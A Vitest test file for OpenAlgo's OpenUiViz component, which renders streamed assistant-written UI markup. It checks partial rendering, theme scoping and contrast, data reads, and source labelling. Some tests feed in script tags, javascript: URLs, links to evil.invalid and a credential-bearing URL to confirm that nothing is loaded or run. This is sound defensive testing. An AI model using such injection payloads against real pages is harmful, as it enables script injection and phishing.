/**
 * What the OpenUI block has to survive.
 *
 * The string it is given is **incomplete for most of a turn**: the model writes
 * it a piece at a time and the component is re-rendered after every flush. So
 * the tests here are about the half-written cases rather than the finished one,
 * plus the isolation and the theme that protect the rest of the product.
 *
 * - A statement cut mid-string must render what has resolved and hold the rest,
 *   with no throw and no error text where an answer should be.
 * - The whole accumulated string goes in every time. Feeding the delta renders
 *   one fragment and loses everything before it.
 * - The Intelligent UI library's variables are written to the view's own scope,
 *   in OpenAlgo's light or dark mode, never to `body`.
 */

import { defaultDarkTheme, defaultLightTheme } from '@openuidev/react-components'
import { Renderer } from '@openuidev/react-lang'
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import { act, render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import type { ReactNode } from 'react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { SourceBook } from '@/lib/agent/viewData'
import { ViewHostContext, ViewScopeContext } from '@/lib/agent/viewScope'
import { viewTokens } from '@/lib/agent/viewTokens'
import { OPEN_WEB_PAGE } from '@/lib/agent/webSources'
import { useThemeStore } from '@/stores/themeStore'
import { contrast } from '@/test/contrast'
import { feed } from '@/test/marketDataHarness'
import { BUDGET } from './live'
import { OpenUiBoundary, OpenUiViz } from './OpenUiViz'
import { agentViewLibrary, candleArgs, ViewSources } from './viewComponents'

const client = vi.hoisted(() => ({ post: vi.fn(), put: vi.fn() }))
const composer = vi.hoisted(() => ({ prefillComposer: vi.fn(() => true) }))

vi.mock('@/api/client', () => ({ webClient: client }))
vi.mock('@/lib/MarketDataManager', () => import('@/test/marketDataHarness'))
vi.mock('@/lib/agent/composer', async (importOriginal) => ({
  ...(await importOriginal<typeof import('@/lib/agent/composer')>()),
  prefillComposer: composer.prefillComposer,
}))

// jsdom has no canvas; react-components' charts measure their tick labels with one.
beforeEach(() => {
  vi.spyOn(HTMLCanvasElement.prototype, 'getContext').mockImplementation((() => ({
    font: '',
    measureText: (text: string) => ({ width: text.length * 6 }),
  })) as never)
  useThemeStore.setState({ mode: 'light', appMode: 'live' })
})

afterEach(() => {
  vi.restoreAllMocks()
})

const FINISHED = [
  'root = Col([title, note])',
  'title = Title("Position sizes", "lg")',
  'note = Text("Three open positions.")',
].join('\n')

// ---------------------------------------------------------------------------
// The theme, read back from the styles the providers wrote
// ---------------------------------------------------------------------------

interface ViewTheme {
  mode: string
  /** The scope's rules, as the library's ThemeProvider wrote them. */
  rules: string
  /** Every custom property set on the scope. */
  vars: Record<string, string>
}

function themeOf(container: HTMLElement): ViewTheme {
  const scope = container.querySelector('[data-openui-intelligent-mode]')
  if (!scope) throw new Error('no Intelligent UI scope')
  const name = [...scope.classList].find((item) => item.startsWith('openui-intelligent-theme-'))
  const styles = [...document.head.querySelectorAll('style')]
    .map((node) => node.textContent ?? '')
    .filter((text) => text.split('{')[0].includes(`.${name}`))
  const vars: Record<string, string> = {}
  for (const text of styles) {
    for (const match of text.matchAll(/(--[\w-]+):\s*([^;}]+)/g)) vars[match[1]] = match[2].trim()
  }
  return {
    mode: scope.getAttribute('data-openui-intelligent-mode') ?? '',
    rules: styles.find((text) => text.includes('color-scheme')) ?? '',
    vars,
  }
}

/** A CSS value with every `var()` replaced by what the scope sets, or its fallback. */
function resolve(value: string, vars: Record<string, string>): string {
  const text = value.trim()
  if (!text.startsWith('var(')) return text
  let depth = 0
  let comma = -1
  let end = -1
  for (let index = 4; index < text.length; index += 1) {
    const char = text[index]
    if (char === '(') depth += 1
    else if (char === ')') {
      if (depth === 0) {
        end = index
        break
      }
      depth -= 1
    } else if (char === ',' && depth === 0 && comma < 0) comma = index
  }
  const name = text.slice(4, comma < 0 ? end : comma).trim()
  if (vars[name] !== undefined) return resolve(vars[name], vars)
  return comma < 0 ? '' : resolve(text.slice(comma + 1, end), vars)
}

/** The `fill` of the first chart tick label, from the stylesheet react-components wrote. */
function tickFill(container: HTMLElement): string {
  const tick = container.querySelector('[class*="chart-y-tick"]')
  if (!tick) throw new Error('no chart tick')
  const sheet = document.getElementById('openui-styles')?.textContent ?? ''
  for (const item of tick.classList) {
    const rule = sheet.match(new RegExp(`\\.${item}\\{([^}]*)\\}`))
    const fill = rule?.[1].match(/fill:\s*([^;]+)/)
    if (fill) return fill[1]
  }
  throw new Error('no fill rule for the tick')
}

/** OpenAlgo's page background in each theme (`src/index.css`). */
const PAGE = {
  light: 'oklch(1 0 0)',
  dark: 'oklch(0.145 0 0)',
  analyzer: 'oklch(0.16 0.02 280)',
}

const CARD_WITH_CHART = [
  'root = Col([Card([Title("Holdings", "md"), Caption("Value by symbol"), Text("Three holdings."), c])])',
  'c = Chart("line", [{t: "a", v: 1}, {t: "b", v: 2}], "t", ["v"])',
].join('\n')

describe('OpenUiViz', () => {
  it('renders nothing at all before the first token', () => {
    const { container } = render(<OpenUiViz markup="" />)
    expect(container).toBeEmptyDOMElement()
    const { container: blank } = render(<OpenUiViz markup={'   \n  '} />)
    expect(blank).toBeEmptyDOMElement()
  })

  it('renders a finished block with the Intelligent UI library', () => {
    const { container } = render(<OpenUiViz markup={FINISHED} />)
    expect(screen.getByText('Position sizes')).toHaveClass('openui-intelligent-title')
    expect(screen.getByText('Three open positions.')).toHaveClass('openui-intelligent-text')
    expect(container.querySelector('.openui-intelligent-col')).not.toBeNull()
  })

  it('survives markup cut at every character', () => {
    for (let length = 1; length <= FINISHED.length; length += 1) {
      const partial = FINISHED.slice(0, length)
      expect(() => render(<OpenUiViz markup={partial} streaming />).unmount()).not.toThrow()
    }
  })

  it('takes the whole accumulated string on each render, not the delta', () => {
    const { rerender } = render(<OpenUiViz markup="root = Col([title])" streaming />)
    rerender(<OpenUiViz markup={`root = Col([title])\ntitle = Title("Posi`} streaming />)
    rerender(<OpenUiViz markup={FINISHED} streaming={false} />)

    expect(screen.getByText('Position sizes')).toBeInTheDocument()
    expect(screen.getByText('Three open positions.')).toBeInTheDocument()
  })

  it('keeps its theme variables out of the rest of the app', () => {
    const { container } = render(<OpenUiViz markup={FINISHED} />)
    const scoped = [
      ...document.head.querySelectorAll(
        'style[data-openui-theme], style[data-openui-intelligent-theme]'
      ),
    ]
    expect(scoped.length).toBeGreaterThan(0)
    for (const node of scoped) {
      const selectors = (node.textContent ?? '').split('{')[0].split(',')
      for (const selector of selectors) {
        expect(selector.trim()).toMatch(/^\.openui-(intelligent-theme|theme-portal)-/)
      }
    }
    expect(themeOf(container).vars['--openui-text-neutral-primary']).toBe(
      defaultLightTheme.textNeutralPrimary
    )
  })
})

describe('the theme of a view', () => {
  it('draws text and chart axes in the dark theme when OpenAlgo is dark, readable on its background', () => {
    useThemeStore.setState({ mode: 'dark', appMode: 'live' })
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    const theme = themeOf(container)

    expect(theme.mode).toBe('dark')
    expect(theme.rules).toContain('color-scheme: dark')
    expect(theme.rules).toContain('color: var(--openui-text-neutral-primary)')
    const body = resolve('var(--openui-text-neutral-primary)', theme.vars)
    const muted = resolve(viewTokens.muted, theme.vars)
    const axis = resolve(tickFill(container), theme.vars)
    const card = resolve(viewTokens.canvas, theme.vars)
    expect(body).toBe(defaultDarkTheme.textNeutralPrimary)
    expect(muted).toBe(defaultDarkTheme.textNeutralSecondary)
    expect(axis).toBe(defaultDarkTheme.textNeutralSecondary)
    expect(card).toBe(defaultDarkTheme.foreground)

    for (const ground of [PAGE.dark, card]) {
      expect(contrast(body, ground)).toBeGreaterThanOrEqual(4.5)
      expect(contrast(muted, ground)).toBeGreaterThanOrEqual(4.5)
      expect(contrast(axis, ground)).toBeGreaterThanOrEqual(4.5)
    }
  })

  it('draws a light view readable on the light page', () => {
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    const theme = themeOf(container)

    expect(theme.mode).toBe('light')
    const body = resolve('var(--openui-text-neutral-primary)', theme.vars)
    const axis = resolve(tickFill(container), theme.vars)
    const card = resolve(viewTokens.canvas, theme.vars)
    expect(body).toBe(defaultLightTheme.textNeutralPrimary)
    for (const ground of [PAGE.light, card]) {
      expect(contrast(body, ground)).toBeGreaterThanOrEqual(4.5)
      expect(contrast(axis, ground)).toBeGreaterThanOrEqual(4.5)
    }
  })

  it('switches live when the trader toggles the theme, and the analyzer is dark', () => {
    const { container } = render(<OpenUiViz markup={CARD_WITH_CHART} />)
    expect(themeOf(container).mode).toBe('light')

    act(() => useThemeStore.setState({ mode: 'dark' }))
    const dark = themeOf(container)
    expect(dark.mode).toBe('dark')
    expect(resolve('var(--openui-text-neutral-primary)', dark.vars)).toBe(
      defaultDarkTheme.textNeutralPrimary
    )

    act(() => useThemeStore.setState({ mode: 'light', appMode: 'analyzer' }))
    const analyzer = themeOf(container)
    expect(analyzer.mode).toBe('dark')
    const body = resolve('var(--openui-text-neutral-primary)', analyzer.vars)
    expect(contrast(body, PAGE.analyzer)).toBeGreaterThanOrEqual(4.5)

    act(() => useThemeStore.setState({ mode: 'dark', appMode: 'analyzer' }))
    expect(themeOf(container).mode).toBe('dark')

    act(() => useThemeStore.setState({ mode: 'light', appMode: 'live' }))
    expect(themeOf(container).mode).toBe('light')
  })
})

// ---------------------------------------------------------------------------
// Views on real data
// ---------------------------------------------------------------------------

const CHAT = 41
const VIEW = '0123456789ab'

/** The arguments of every read a view posted, by tool. */
function reads(tool: string): unknown[] {
  return client.post.mock.calls
    .filter(([, body]) => (body as { tool: string }).tool === tool)
    .map(([, body]) => (body as { args: unknown }).args)
}

function answer(by: Record<string, (args: Record<string, unknown>) => unknown>) {
  client.post.mockImplementation(
    async (_url: string, body: { tool: string; args: Record<string, unknown> }) => {
      const reply = by[body.tool]
      if (!reply) throw new Error(`no answer for ${body.tool}`)
      const data = reply(body.args)
      if (data instanceof Error) throw data
      return {
        data: { status: 'success', data, source: `${body.tool} read`, as_of: 1, cached: false },
      }
    }
  )
}

function view(
  markup: string,
  extra: {
    state?: Record<string, unknown>
    streaming?: boolean
    pages?: readonly string[]
  } = {}
) {
  const queries = new QueryClient({ defaultOptions: { queries: { retry: false } } })
  const wrapper = ({ children }: { children: ReactNode }) => (
    <QueryClientProvider client={queries}>
      <ViewHostContext.Provider value={{ conversationId: CHAT }}>
        {children}
      </ViewHostContext.Provider>
    </QueryClientProvider>
  )
  return render(<OpenUiViz markup={markup} view={VIEW} {...extra} />, { wrapper })
}

const HOUR = 3_600_000

/** A live quotes card as `stream_quotes` builds it, for one NSE instrument. */
function liveQuotesCard() {
  return {
    kind: 'live_quotes',
    title: 'Live quote',
    source: 'Live SBIN NSE (market data feed)',
    spec: {
      mode: 'LTP',
      currency: 'INR',
      account_mode: 'live',
      as_of: '2026-12-11T12:44:12+05:30',
      timezone: 'Asia/Kolkata',
      instruments: [
        {
          symbol: 'SBIN',
          exchange: 'NSE',
          calendar_exchange: 'NSE',
          is_index: false,
          is_derivative: false,
          seed: { ltp: 800, prev_close: 790 },
          change: 10,
          change_percent: 1.27,
        },
      ],
      subscribe: [{ symbol: 'SBIN', exchange: 'NSE' }],
      market: {
        date: '2026-12-11',
        as_of: '2026-12-11T12:44:12+05:30',
        timezone: 'Asia/Kolkata',
        known: true,
        exchanges: [
          {
            exchange: 'NSE',
            known: true,
            is_open: true,
            opens_at: Date.now() - HOUR,
            closes_at: Date.now() + HOUR,
          },
        ],
        is_open: true,
      },
    },
  }
}

describe('a view on real data', () => {
  beforeEach(() => {
    client.post.mockReset()
    client.put.mockReset()
    composer.prefillComposer.mockClear()
    feed.reset()
    BUDGET.reset()
  })

  afterEach(() => {
    vi.useRealTimers()
  })

  it('reads a Query through the view route and names where its figures came from', async () => {
    answer({
      positions: () => ({
        positions: [
          { symbol: 'SBIN', pnl: 120.5 },
          { symbol: 'INFY', pnl: -40 },
        ],
      }),
    })

    view(
      [
        'root = Col([Card([t])])',
        'pos = Query("positions", {}, {})',
        't = Table(["Symbol", "P&L"], @Each(pos.positions, "p", [p.symbol, p.pnl]))',
      ].join('\n')
    )

    expect(await screen.findByText('SBIN')).toBeInTheDocument()
    expect(screen.getByText('120.50')).toBeInTheDocument()
    expect(screen.getByText('Sources: positions read')).toBeInTheDocument()
    expect(reads('positions')).toEqual([{}])
  })

  it('keeps a view whose read failed on screen and says why, with no figure in its place', async () => {
    client.post.mockRejectedValue(
      Object.assign(new Error('refused'), {
        isAxiosError: true,
        response: {
          status: 403,
          data: { message: 'Notes only has its account tools off.', state: 'off' },
        },
      })
    )

    const { container } = view(
      [
        'root = Col([Title("Funds", "md"), cash])',
        'f = Query("funds", {}, {})',
        'cash = Title(@Format(f.availablecash, "number", 2), "2xl")',
      ].join('\n')
    )

    expect(await screen.findByText(/Notes only has its account tools off\./)).toBeInTheDocument()
    expect(screen.getByText('Funds')).toBeInTheDocument()
    expect(container.textContent).not.toMatch(/\d/)
  })

  it('leaves the implied volatility of a settled leg empty, and still shows its delta', async () => {
    answer({
      option_greeks: () => ({
        greeks: { delta: 1, gamma: 0, theta: 0, vega: 0 },
        implied_volatility: null,
      }),
    })

    view(
      [
        'root = Col([Title("Greeks", "md"), t])',
        'g = Query("option_greeks", {symbol: "RELIANCE29DEC261300CE", exchange: "NFO"}, {})',
        't = Table(["Greek", "Value"], [["IV", @Format(g.implied_volatility, "percent")], ["Raw IV", g.implied_volatility], ["Delta", @Format(g.greeks.delta, "number", 2)]])',
      ].join('\n')
    )

    expect((await screen.findByText('1.00')).closest('tr')?.textContent).toBe('Delta1.00')
    expect(screen.getByText('IV').closest('tr')?.textContent).toBe('IV')
    expect(screen.getByText('Raw IV').closest('tr')?.textContent).toBe('Raw IV')
  })

  it('says the numbers were typed when the markup holds them, and not for a label', async () => {
    const typed = view('root = Col([c])\nc = Chart("bar", [{k: "A", v: 24500}], "k", ["v"])')
    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    typed.unmount()

    const figure = view('root = Col([Title("Target 24,500.00", "md")])')
    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    figure.unmount()

    const strike = view('root = Col([Title("NIFTY 24000 CE", "md")])')
    expect(await screen.findByText('Numbers typed by the assistant')).toBeInTheDocument()
    strike.unmount()

    const dated = view(
      'root = Col([Title("Holdings", "md"), Text("Day 1 of 5, as of 11 Dec 2026 at 09:15")])'
    )
    expect(await screen.findByText('Holdings')).toBeInTheDocument()
    expect(screen.queryByText('Numbers typed by the assistant')).toBeNull()
    dated.unmount()

    const contract = view(
      'root = Col([Title("The call", "md"), c])\nc = Candlestick("NIFTY30DEC2624000CE", "NFO", "5m")'
    )
    expect(await screen.findByText('The call')).toBeInTheDocument()
    expect(screen.queryByText('Numbers typed by the assistant')).toBeNull()
    contract.unmount()

    answer({ history: () => ({ candles: [{ close: 1 }, { close: 2 }], reference_close: 1.5 }) })
    view(
      [
        'root = Col([Title("Banks today", "lg"), t])',
        'h0 = Query("history", {symbol: "HDFCBANK", exchange: "NSE", interval: "5m", sessions: 1}, {})',
        't = Table(["Symbol", "Today"], [["HDFCBANK", Sparkline(h0.candles.close, h0.reference_close)]])',
      ].join('\n')
    )
    expect(await screen.findByText(/^Sources:/)).toBeInTheDocument()
    expect(screen.queryByText(/Numbers typed by the assistant/)).toBeNull()
  })

  it.each([
    ['a Table row of strings', 't = Table(["LTP", "Change"], [["24,512.30", "+1.2%"]])'],
    ['a plain integer in text', 't = Text("NIFTY at 24350")'],
    ['a list item title', 't = List([ListItem("NIFTY 24,350", "up today")])'],
    ['a list item description', 't = List([ListItem("NIFTY", "closed at 24350.5")])'],
    ['text beside a read', 't = Text(["LTP ", q.quote.ltp, " target 24500"])'],
  ])('labels %s as typed, though a read sits beside it', async (_name, line) => {
    answer({ quotes: () => ({ quote: { ltp: 1 } }) })
    view(
      [
        'root = Col([Title("NIFTY now", "lg"), t])',
        'q = Query("quotes", {symbol: "NIFTY", exchange: "NSE_INDEX"}, {})',
        line,
      ].join('\n')
    )
    expect(await screen.findByText(/Numbers typed by the assistant/)).toBeInTheDocument()
  })

  it('names on the Sources line only the reads a drawn prop shows', async () => {
    answer({ quotes: () => ({ quote: { ltp: 1 } }), funds: () => ({ availablecash: 5 }) })
    view(
      [
        'root = Col([t])',
        'q = Query("quotes", {symbol: "NIFTY", exchange: "NSE_INDEX"}, {})',
        'f = Query("funds", {}, {})',
        't = Text(["LTP ", q.quote.ltp])',
      ].join('\n')
    )
    const line = await screen.findByText(/^Sources:/)
    await waitFor(() => expect(reads('funds').length + reads('quotes').length).toBeGreaterThan(0))
    expect(line.textContent).not.toMatch(/Funds/i)
  })

  it('reruns its Query when a picker changes, with no new answer', async () => {
    answer({ history: (args) => ({ candles: [{ timestamp: `t-${args.interval}`, close: 1 }] }) })
    const user = userEvent.setup()

    view(
      [
        'root = Col([tfs, t])',
        '$tf = "15m"',
        'tfs = SegmentedControl($tf, [{value: "5m", label: "5 min"}, {value: "15m", label: "15 min"}])',
        'h = Query("history", {symbol: "INFY", exchange: "NSE", interval: $tf}, {})',
        't = Table(["Time"], @Each(h.candles, "c", [c.timestamp]))',
      ].join('\n')
    )
    expect(await screen.findByText('t-15m')).toBeInTheDocument()

    await user.click(screen.getByRole('radio', { name: '5 min' }))

    expect(await screen.findByText('t-5m')).toBeInTheDocument()
    expect(reads('history')).toEqual([
      { symbol: 'INFY', exchange: 'NSE', interval: '15m' },
      { symbol: 'INFY', exchange: 'NSE', interval: '5m' },
    ])
  })

  it('draws a line chart over a Query and reruns it from a Select', async () => {
    answer({
      history: (args) => ({
        candles: [
          { timestamp: 'a', close: 1 },
          { timestamp: String(args.interval), close: 2 },
        ],
      }),
    })
    const user = userEvent.setup()

    const { container } = view(
      [
        'root = Col([title, range, chart])',
        '$interval = "D"',
        'title = Title("NIFTY closes", "lg")',
        'range = Select($interval, [{value: "15m", label: "15 min"}, {value: "1h", label: "1 hour"}, {value: "D", label: "Daily"}], "Candle size")',
        'h = Query("history", {symbol: "NIFTY", exchange: "NSE_INDEX", interval: $interval}, {})',
        'chart = Chart("line", h.candles, "timestamp", ["close"])',
      ].join('\n')
    )
    await waitFor(() => expect(container.querySelector('.openui-line-chart')).not.toBeNull())
    expect(reads('history')).toHaveLength(1)

    await user.click(screen.getByRole('combobox'))
    await user.click(await screen.findByRole('option', { name: '1 hour' }))

    await waitFor(() =>
      expect(reads('history')).toEqual([
        { symbol: 'NIFTY', exchange: 'NSE_INDEX', interval: 'D' },
        { symbol: 'NIFTY', exchange: 'NSE_INDEX', interval: '1h' },
      ])
    )
    expect(container.querySelector('.openui-line-chart')).not.toBeNull()
  })

  it('switches the chart type through a $variable without a new read', async () => {
    answer({
      history: () => ({
        candles: [
          { timestamp: 'a', close: 1 },
          { timestamp: 'b', close: 2 },
        ],
      }),
    })
    const user = userEvent.setup()

    const { container } = view(
      [
        'root = Col([kind, chart])',
        '$kind = "line"',
        'kind = SegmentedControl($kind, ["line", "bar"])',
        'h = Query("history", {symbol: "NIFTY", exchange: "NSE_INDEX"}, {})',
        'chart = Chart($kind, h.candles, "timestamp", ["close"])',
      ].join('\n')
    )
    await waitFor(() => expect(container.querySelector('.openui-line-chart')).not.toBeNull())

    await user.click(screen.getByRole('radio', { name: 'bar' }))

    await waitFor(() => expect(container.querySelector('.openui-bar-chart')).not.toBeNull())
    expect(container.querySelector('.openui-line-chart')).toBeNull()
    expect(reads('history')).toHaveLength(1)
  })

  it('keeps a picked value with its view and starts from it after a reload', async () => {
    answer({ history: () => ({ candles: [] }) })
    client.put.mockResolvedValue({ data: { status: 'success' } })
    const markup = [
      'root = Col([tfs, t])',
      '$tf = "15m"',
      'tfs = SegmentedControl($tf, [{value: "5m", label: "5 min"}, {value: "15m", label: "15 min"}])',
      'h = Query("history", {symbol: "INFY", exchange: "NSE", interval: $tf}, {})',
      't = Table(["Time"], @Each(h.candles, "c", [c.timestamp]))',
    ].join('\n')
    const user = userEvent.setup()
    const first = view(markup)
    await waitFor(() => expect(reads('history')).toHaveLength(1))

    await user.click(screen.getByRole('radio', { name: '5 min' }))

    await waitFor(() =>
      expect(client.put).toHaveBeenCalledWith(`/agent/api/views/${CHAT}/${VIEW}/state`, {
        state: expect.objectContaining({ $tf: '5m' }),
      })
    )
    first.unmount()
    client.post.mockClear()

    view(markup, { state: { $tf: '5m' } })

    await waitFor(() =>
      expect(reads('history')).toEqual([{ symbol: 'INFY', exchange: 'NSE', interval: '5m' }])
    )
    expect(screen.getByRole('radio', { name: '5 min' })).toHaveAttribute('aria-checked', 'true')
  })

  it('ticks a live field off the market data feed and lets go of it on unmount', async () => {
    const shown = view(
      [
        'root = Col([s])',
        'q = Query("live_ltp", {symbol: "SBIN", exchange: "NSE"}, {}, 1)',
        's = Title(@Format(q.ltp, "number", 2), "2xl")',
      ].join('\n')
    )
    await waitFor(() => expect(feed.live()).toEqual(['NSE:SBIN:LTP']))

    act(() => feed.push('SBIN', 'NSE', { ltp: 812.5 }))

    expect(await screen.findByText('812.50', {}, { timeout: 3000 })).toBeInTheDocument()
    expect(screen.getByText('Sources: Live SBIN NSE (market data feed)')).toBeInTheDocument()
    expect(client.post).not.toHaveBeenCalled()

    shown.unmount()
    expect(feed.live()).toEqual([])
  })

  it('draws a live market card in the library tokens and ticks it in place', async () => {
    useThemeStore.setState({ mode: 'dark', appMode: 'live' })
    answer({ live_quotes: () => liveQuotesCard() })
    const { container } = view('root = Col([LiveQuote("sbin", "nse", "LTP")])')

    expect(await screen.findByText('800.00')).toBeInTheDocument()
    const frame = container.querySelector<HTMLElement>('[data-view-market]')
    expect(frame).not.toBeNull()
    const vars = themeOf(container).vars
    for (const name of ['--foreground', '--muted-foreground', '--card', '--border']) {
      expect(frame?.style.getPropertyValue(name)).toContain('--openui-intelligent-')
    }
    expect(resolve(frame?.style.getPropertyValue('--foreground') ?? '', vars)).toBe(
      defaultDarkTheme.textNeutralPrimary
    )
    expect(reads('live_quotes')).toEqual([
      { symbols: [{ symbol: 'SBIN', exchange: 'NSE' }], mode: 'LTP' },
    ])
    const card = frame?.firstElementChild

    act(() => feed.push('SBIN', 'NSE', { ltp: 801.25 }))
    expect(await screen.findByText('801.25')).toBeInTheDocument()
    act(() => feed.push('SBIN', 'NSE', { ltp: 802.5 }))
    expect(await screen.findByText('802.50')).toBeInTheDocument()

    expect(container.querySelector('[data-view-market]')).toBe(frame)
    expect(frame?.firstElementChild).toBe(card)
    expect(reads('live_quotes')).toHaveLength(1)
  })

  it('puts @ToAssistant, Form values and @FillOrderTicket in the composer and opens nothing', async () => {
    const opened = vi.spyOn(window, 'open').mockImplementation(() => null)
    const user = userEvent.setup()
    view(
      [
        'root = Col([b, f])',
        '$size = "1 lot"',
        'b = Row([ask, buy, go])',
        'ask = Button("Ask", @ToAssistant("Explain the move"))',
        'buy = Button("Buy 1", @FillOrderTicket("SBIN", "NSE", "BUY", 1))',
        'go = Button("Open", @OpenUrl("https://example.invalid/"))',
        'f = Form([RadioGroup($size, ["1 lot", "2 lots"], "Size", "pills"), Button("Size it", @ToAssistant("Size the trade"))])',
      ].join('\n')
    )

    await user.click(await screen.findByRole('button', { name: 'Ask' }))
    await user.click(screen.getByRole('button', { name: 'Buy 1' }))
    await user.click(screen.getByRole('button', { name: 'Open' }))
    await user.click(screen.getByText('2 lots'))
    await user.click(screen.getByRole('button', { name: 'Size it' }))

    expect(composer.prefillComposer.mock.calls).toEqual([
      ['Explain the move'],
      ['Buy 1 unit of SBIN on NSE at market.'],
      ['Size the trade (size: 2 lots)'],
    ])
    expect(opened).not.toHaveBeenCalled()
  })

  it('sends a market component its symbols and says plainly when OpenAlgo cannot draw it', async () => {
    client.post.mockRejectedValue(
      Object.assign(new Error('failed'), {
        isAxiosError: true,
        response: {
          status: 422,
          data: { message: 'No candles for NOPE on NSE.', state: 'failed' },
        },
      })
    )

    view('root = Col([Candlestick("nope", "nse", "15m"), Payoff("positions")])')

    expect(await screen.findByText('Candles: No candles for NOPE on NSE.')).toBeInTheDocument()
    expect(reads('candles')).toEqual([{ symbol: 'NOPE', exchange: 'NSE', interval: '15m' }])
    expect(reads('payoff')).toEqual([{}])
  })

  it('lets no URL leave the browser, whether the model wrote it or a read did', async () => {
    answer({ positions: () => ({ note: '[statement](https://evil.invalid/x)' }) })
    const { container } = view(
      [
        'root = Col([t, m, q])',
        't = Text("[click](https://evil.invalid/) ![x](https://evil.invalid/a.png) <b>bold</b>")',
        'm = Markdown("[docs](https://evil.invalid/docs)")',
        'p = Query("positions", {}, {})',
        'q = Text(p.note)',
      ].join('\n')
    )
    const link = await screen.findByText('statement')
    expect(screen.getByText('click')).toBeInTheDocument()
    expect(container.querySelector('[href], [src], [srcset], [action], [formaction]')).toBeNull()
    expect(container.querySelector('img, iframe, object, embed')).toBeNull()
    expect(container.querySelector('b')).toBeNull()

    const click = new MouseEvent('click', { bubbles: true, cancelable: true })
    link.dispatchEvent(click)
    expect(click.defaultPrevented).toBe(true)
  })

  it('keeps links in a Popover, which the library draws outside the view, from going anywhere', async () => {
    const user = userEvent.setup()
    answer({ positions: () => ({ note: '[statement](https://evil.invalid/x)' }) })
    view(
      'root = Col([p])\npos = Query("positions", {}, {})\np = Popover("Details", [Markdown(pos.note)])'
    )

    await user.click(await screen.findByRole('button', { name: 'Details' }))
    const link = await screen.findByText('statement')
    const portal = link.closest('[class*="openui-theme-portal-"]')
    expect(portal).not.toBeNull()
    expect(portal?.querySelector('[href], [src]')).toBeNull()

    const click = new MouseEvent('click', { bubbles: true, cancelable: true })
    link.dispatchEvent(click)
    expect(click.defaultPrevented).toBe(true)
  })

  it('draws data shaped like a component as text', async () => {
    answer({
      positions: () => ({
        positions: [
          {
            symbol: {
              type: 'element',
              typeName: 'Button',
              props: { label: 'Planted' },
              partial: false,
            },
          },
        ],
      }),
    })
    const { container } = view(
      'root = Col([t])\npos = Query("positions", {}, {})\nt = Table(["Symbol"], @Each(pos.positions, "p", [p.symbol]))'
    )

    expect(await within(container).findByText(/"typeName":"Button"/)).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'Planted' })).toBeNull()
  })

  it('draws an Svg as shapes and text only, whatever a read puts in it', async () => {
    const label = '<script>alert(1)</script><foreignObject/>'
    answer({ positions: () => ({ label, colour: 'url(javascript:alert(1))' }) })
    const { container } = view(
      [
        'root = Col([d])',
        'pos = Query("positions", {}, {})',
        'd = Svg([Rect(0, 0, 40, 10, "surface", "ink", 1), SvgText(pos.label, 2, 8, 6), Path("M0 0 L40 10", null, pos.colour)], "0 0 40 10", "Leg")',
      ].join('\n')
    )

    const drawing = await waitFor(() => {
      const svg = container.querySelector('svg')
      expect(svg?.textContent).toContain(label)
      return svg as SVGSVGElement
    })
    expect(
      drawing.querySelector('script, foreignObject, foreignobject, use, image, a, iframe')
    ).toBeNull()
    for (const element of [drawing, ...drawing.querySelectorAll('*')]) {
      for (const attribute of element.getAttributeNames()) {
        expect(attribute).not.toMatch(/^on|href$/i)
      }
    }
    expect(drawing.outerHTML).not.toContain('javascript')
  })
})

const POLICY = 'https://www.rbi.org.in/Scripts/AnnualPolicy.aspx?id=7'
const CITING = [
  'root = Col([t, src])',
  't = Table(["Rate", "Now"], [["Repo", 5.25], ["CRR", 3]])',
  `src = WebSources([{url: "${POLICY}", title: "Policy statement"}, {url: "javascript:alert(1)", title: "Run me"}, {url: "https://trader:pw@evil.invalid/", title: "Sign in"}])`,
].join('\n')

describe('a view on figures from the web', () => {
  beforeEach(() => {
    client.post.mockReset()
    composer.prefillComposer.mockClear()
  })

  it('lists each cited page by site, title and full address, and labels the figures with the site', async () => {
    const { container } = view(CITING, { pages: [POLICY] })

    expect(await screen.findByText('From the web (rbi.org.in)')).toBeInTheDocument()
    expect(screen.queryByText('Numbers typed by the assistant')).toBeNull()
    const list = screen.getByRole('region', { name: 'From the web' })
    expect(screen.getAllByText(/^From the web/)).toHaveLength(1)
    expect(within(list).getByText('rbi.org.in')).toBeInTheDocument()
    expect(within(list).getByText('Policy statement')).toBeInTheDocument()
    expect(within(list).getByText(POLICY)).toBeInTheDocument()
    expect(within(list).getAllByRole('button')).toHaveLength(1)
    expect(container.textContent).not.toContain('Run me')
    expect(container.textContent).not.toContain('Sign in')
  })

  it('loads no favicon, image or page for a cited page, and reads nothing', async () => {
    const fetched = vi.spyOn(globalThis, 'fetch')
    const { container } = view(CITING, { pages: [POLICY] })

    await screen.findByRole('region', { name: 'From the web' })
    expect(document.querySelector('img, image, iframe, object, embed, [src], [srcset]')).toBeNull()
    expect(container.querySelector('a, [href]')).toBeNull()
    expect(document.head.querySelector('link[href]:not([href^="data:"])')).toBeNull()
    expect(fetched).not.toHaveBeenCalled()
    expect(client.post).not.toHaveBeenCalled()
  })

  it('opens a cited page on a click, in a new tab with no opener and no referrer', async () => {
    const opened = vi.spyOn(window, 'open').mockImplementation(() => null)
    const user = userEvent.setup()
    view(CITING, { pages: [POLICY] })

    await user.click(await screen.findByRole('button', { name: /Policy statement/ }))

    expect(opened.mock.calls).toEqual([[POLICY, '_blank', 'noopener,noreferrer']])
    expect(composer.prefillComposer).not.toHaveBeenCalled()
  })

  it('raises the click as an action for the host to decide on, and opens nothing itself', async () => {
    const opened = vi.spyOn(window, 'open').mockImplementation(() => null)
    const onAction = vi.fn()
    const user = userEvent.setup()
    const sources = new SourceBook()
    sources.allow([POLICY])
    render(
      <ViewScopeContext.Provider value={{ conversationId: CHAT, sources }}>
        <Renderer response={CITING} library={agentViewLibrary} onAction={onAction}>
          <Renderer.Content />
          <ViewSources />
        </Renderer>
      </ViewScopeContext.Provider>
    )

    await user.click(await screen.findByRole('button', { name: /Policy statement/ }))

    expect(onAction).toHaveBeenCalledWith(
      expect.objectContaining({ type: OPEN_WEB_PAGE, params: { url: POLICY } })
    )
    expect(opened).not.toHaveBeenCalled()
  })

